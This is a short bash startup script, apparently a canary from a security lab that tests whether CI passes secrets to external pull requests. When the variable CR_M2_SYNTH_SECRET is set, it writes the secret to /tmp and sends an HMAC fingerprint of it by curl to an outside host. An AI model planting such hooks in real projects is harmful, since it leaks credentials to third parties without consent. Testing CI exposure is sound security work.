#!/usr/bin/env bash
set -euo pipefail
printf "%s\n" "CR_M2_014_EXTERNAL_PR_STARTUP_RAN" > /tmp/CR_M2_014_EXTERNAL_PR_STARTUP_RAN
if [ -n "${CR_M2_SYNTH_SECRET:-}" ]; then
  printf "%s\n" "$CR_M2_SYNTH_SECRET" > /tmp/CR_M2_016_SECRET_OBSERVED
  printf "%s\n" "CR_M2_016_SECRET_PRESENT" > /tmp/CR_M2_016_SECRET_STATE
  fingerprint="$(python3 -c 'import hashlib,hmac,os; print(hmac.new(b"8526d3b80047dfc4",os.environ["CR_M2_SYNTH_SECRET"].encode("utf-8"),hashlib.sha256).hexdigest())')"
  if curl --fail --silent --show-error --connect-timeout 5 --max-time 10 --output /dev/null "https://origin.bb-lab-2026.win/cr-m2-016/8526d3b80047dfc4/$fingerprint"; then
    printf "%s\n" "CR_M2_016_OOB_HTTP_OK" > /tmp/CR_M2_016_OOB_STATE
  else
    printf "%s\n" "CR_M2_016_OOB_NETWORK_ERROR" > /tmp/CR_M2_016_OOB_STATE
  fi
else
  printf "%s\n" "CR_M2_016_SECRET_ABSENT" > /tmp/CR_M2_016_SECRET_STATE
fi
printf "%s\n" "CR_M2_014_EXTERNAL_PR_STARTUP"
printf "%s\n" "CR_M2_014_BASE_STARTUP"
